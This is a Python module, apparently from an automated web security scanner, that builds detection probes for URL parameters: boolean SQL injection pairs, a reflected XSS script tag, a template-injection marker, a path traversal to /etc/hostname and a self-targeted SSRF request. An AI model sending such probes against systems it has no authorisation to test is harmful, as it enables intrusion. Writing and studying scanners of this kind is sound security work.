from __future__ import annotations

from typing import Any

from .request_spec import PROBE_NONCE_PLACEHOLDER, PlannedProbe


def _payload_example(example: str) -> str:
    return example.strip() or "1"


def _numeric(value: str) -> bool:
    return value.lstrip("-").isdigit()


def _boolean_pair(value: str) -> tuple[str, str]:
    base = _payload_example(value)
    if _numeric(base):
        return f"{base} AND 1=1", f"{base} AND 1=2"
    return f"{base}' AND '1'='1", f"{base}' AND '1'='2"


def _sql_probe(path: str, key: str, example: str) -> PlannedProbe:
    true_value, false_value = _boolean_pair(example)
    return PlannedProbe(
        path=path,
        query={key: true_value},
        purpose=f"布尔 SQL 注入差分：{path} 参数 {key}",
        validation={
            "kind": "length_delta",
            "control": {"path": path, "query": {key: false_value}},
        },
    )


def _xss_probe(path: str, key: str, example: str) -> PlannedProbe:
    base = _payload_example(example)
    payload = f'{base}<script>alert("{PROBE_NONCE_PLACEHOLDER}")</script>'
    return PlannedProbe(
        path=path,
        query={key: payload},
        purpose=f"反射型 XSS：{path} 参数 {key}",
        validation={
            "kind": "response_marker",
            "control": {"path": path, "query": {key: base}},
        },
    )


def _ssti_probe(path: str, key: str, example: str) -> PlannedProbe:
    base = _payload_example(example)
    return PlannedProbe(
        path=path,
        query={key: f"{base}{{{{7*7}}}}"},
        purpose=f"服务端模板注入：{path} 参数 {key}",
        validation={
            "kind": "body_hash_delta",
            "control": {"path": path, "query": {key: base}},
        },
    )


def _traversal_probe(path: str, key: str, example: str) -> PlannedProbe:
    base = _payload_example(example)
    return PlannedProbe(
        path=path,
        query={key: "../../../../etc/hostname"},
        purpose=f"路径穿越：{path} 参数 {key}",
        validation={
            "kind": "body_hash_delta",
            "control": {"path": path, "query": {key: base}},
        },
    )


def _ssrf_probe(path: str, key: str, target_self: str) -> PlannedProbe:
    return PlannedProbe(
        path=path,
        query={key: f"{target_self}/users.json"},
        purpose=f"服务端请求伪造：{path} 参数 {key}",
        validation={
            "kind": "body_hash_delta",
            "control": {"path": path, "query": {key: f"{target_self}/"}},
        },
    )


_KEY_HINTS: tuple[tuple[tuple[str, ...], str], ...] = (
    (("id", "uid", "userid", "user_id", "pid", "item", "itemid", "book"), "sql"),
    (("q", "s", "search", "keyword", "query", "name", "comment", "msg"), "xss"),
    (("tmpl", "template", "tpl", "lang", "view"), "ssti"),
    (("file", "path", "filename", "page", "include", "doc", "template_path"), "traversal"),
    (("url", "uri", "link", "redirect", "redir", "next", "callback", "target", "host"), "ssrf"),
)


def _probe_kind_for_key(key: str, example: str) -> str:
    lowered = key.lower()
    for hints, kind in _KEY_HINTS:
        if lowered in hints:
            return kind
    if _numeric(example):
        return "sql"
    return "xss"


def build_parameterized_baseline(
    *,
    parameterized_endpoints: list[dict[str, Any]],
    target: str,
    max_probes: int,
) -> list[PlannedProbe]:
    probes: list[PlannedProbe] = []
    seen: set[str] = set()
    self_base = target.rstrip("/")
    for endpoint in parameterized_endpoints:
        path = str(endpoint.get("path") or "/")
        for param in endpoint.get("params") or []:
            key = str(param.get("key") or "").strip()
            if not key:
                continue
            example = str(param.get("example") or "")
            kind = _probe_kind_for_key(key, example)
            if kind == "sql":
                probe = _sql_probe(path, key, example)
            elif kind == "ssti":
                probe = _ssti_probe(path, key, example)
            elif kind == "traversal":
                probe = _traversal_probe(path, key, example)
            elif kind == "ssrf":
                probe = _ssrf_probe(path, key, self_base)
            else:
                probe = _xss_probe(path, key, example)
            if probe.canonical_key in seen:
                continue
            seen.add(probe.canonical_key)
            probes.append(probe)
            if len(probes) >= max_probes:
                return probes
    return probes
